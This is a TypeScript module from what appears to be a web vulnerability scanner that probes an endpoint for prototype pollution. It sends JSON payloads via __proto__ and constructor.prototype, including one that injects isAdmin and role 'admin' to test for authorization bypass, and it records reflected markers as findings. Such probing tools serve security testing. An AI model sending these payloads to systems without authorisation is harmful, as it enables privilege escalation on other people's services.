import { request, type FetchResult } from "../core/http.js";
import { normalizeBody, charSimilarity } from "../core/text.js";
import { judge } from "../core/verdict.js";
import { writeJson, writeArtifact } from "../core/artifacts.js";

/** Prototype pollution surface probe: JSON body / query gadgets that, when
 *  merged into objects, poison Object.prototype. Detection is by response
 *  differential + reflected key in serialized output (observable signatures:
 *  __proto__ echoed in error, "constructor" accepted, polluted "isAdmin"
 *  changing authorization outcome). The marker reflection and prototype-key
 *  echo rules are module-local; whether a response is real content — not a
 *  login wall, WAF block, or a 4xx that merely echoes the request back — is
 *  decided by core/verdict. */

export interface ProtoInput {
  readonly url: string;
  readonly method?: string;
  /** JSON body template; pollution keys get merged in */
  readonly bodyTemplate?: string;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
}
export interface ProtoCase {
  readonly vector: string;
  readonly payload: string;
  readonly status: number;
  readonly bodyPrefix: string;
  readonly reflected: boolean;
  readonly errorEcho: boolean;
}
export interface ProtoResult {
  readonly probed: number;
  readonly findings: { vector: string; payload: string; status: number; evidence: string }[];
  readonly cases: ProtoCase[];
  readonly artifacts: { path: string; bytes: number }[];
}

const VECTORS: { vector: string; payload: Record<string, unknown> }[] = [
  { vector: "json.__proto__.direct", payload: JSON.parse('{"__proto__":{"polluted":"PPMARK"}}') },
  { vector: "json.constructor.prototype", payload: JSON.parse('{"constructor":{"prototype":{"polluted":"PPMARK"}}}') },
  { vector: "json.dot-path", payload: JSON.parse('{"__proto__.polluted":"PPMARK"}') },
  { vector: "json.array-index", payload: JSON.parse('{"__proto__":{"0":"PPMARK"}}') },
  { vector: "json.json-bomb", payload: JSON.parse('{"__proto__":{"isAdmin":true,"admin":true,"role":"admin","isAdmin2":true}}') },
];

const MARKER = "PPMARK";
/** A prototype key echoed on an otherwise near-identical page is noise; below this similarity it is a signal. */
const ECHO_SIM_MAX = 0.95;

export const probePrototype = async (input: ProtoInput): Promise<ProtoResult> => {
  const method = input.method ?? "POST";
  const send = async (body: string): Promise<FetchResult> =>
    request(input.url, { method, body, headers: { "content-type": "application/json", ...(input.headers ?? {}) }, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000, identity: { kind: "cookie", value: input.cookie } as const });
  const baseBody = input.bodyTemplate ?? "{}";
  const baseline = await send(baseBody);
  const cases: ProtoCase[] = [];
  const findings: ProtoResult["findings"] = [];
  const requestedPath = new URL(input.url).pathname;
  for (const v of VECTORS) {
    let merged: string;
    try {
      if (input.bodyTemplate) {
        const t = JSON.parse(input.bodyTemplate) as Record<string, unknown>;
        merged = JSON.stringify({ ...t, ...v.payload });
      } else merged = JSON.stringify(v.payload);
    } catch { merged = JSON.stringify(v.payload); }
    const r = await send(merged);
    const reflected = r.body.includes(MARKER);
    const errorEcho = /__proto__|constructor|prototype/i.test(r.body);
    cases.push({ vector: v.vector, payload: merged.slice(0, 200), status: r.status, bodyPrefix: r.body.slice(0, 120), reflected, errorEcho });
    // Only a real, changed response is evidence. A login wall, WAF page, redirect or a 4xx that
    // merely echoes the request body back ("unknown field __proto__") says nothing about a merge.
    const j = judge({ unchanged: baseline }, r, { requestedPath });
    if (j.kind === "miss") continue;
    const sim = charSimilarity(normalizeBody(baseline.body), normalizeBody(r.body));
    if (reflected) findings.push({ vector: v.vector, payload: merged.slice(0, 200), status: r.status, evidence: `pollution key reflected in response (server merged __proto__ into object graph, ${j.evidence})` });
    else if (errorEcho && sim < ECHO_SIM_MAX) findings.push({ vector: v.vector, payload: merged.slice(0, 200), status: r.status, evidence: `prototype key echoed in output, sim=${sim.toFixed(3)} (${j.evidence})` });
  }
  const artifacts = [
    await writeJson(input.outputRoot, "proto_cases.json", cases),
    await writeArtifact(input.outputRoot, "proto_findings.md", ["# Prototype pollution surface", "", ...findings.map(f => `- **${f.vector}** status=${f.status} — ${f.evidence}\n  - payload: \`${f.payload.slice(0, 120)}\``)].join("\n")),
  ];
  return { probed: VECTORS.length, findings, cases, artifacts };
};
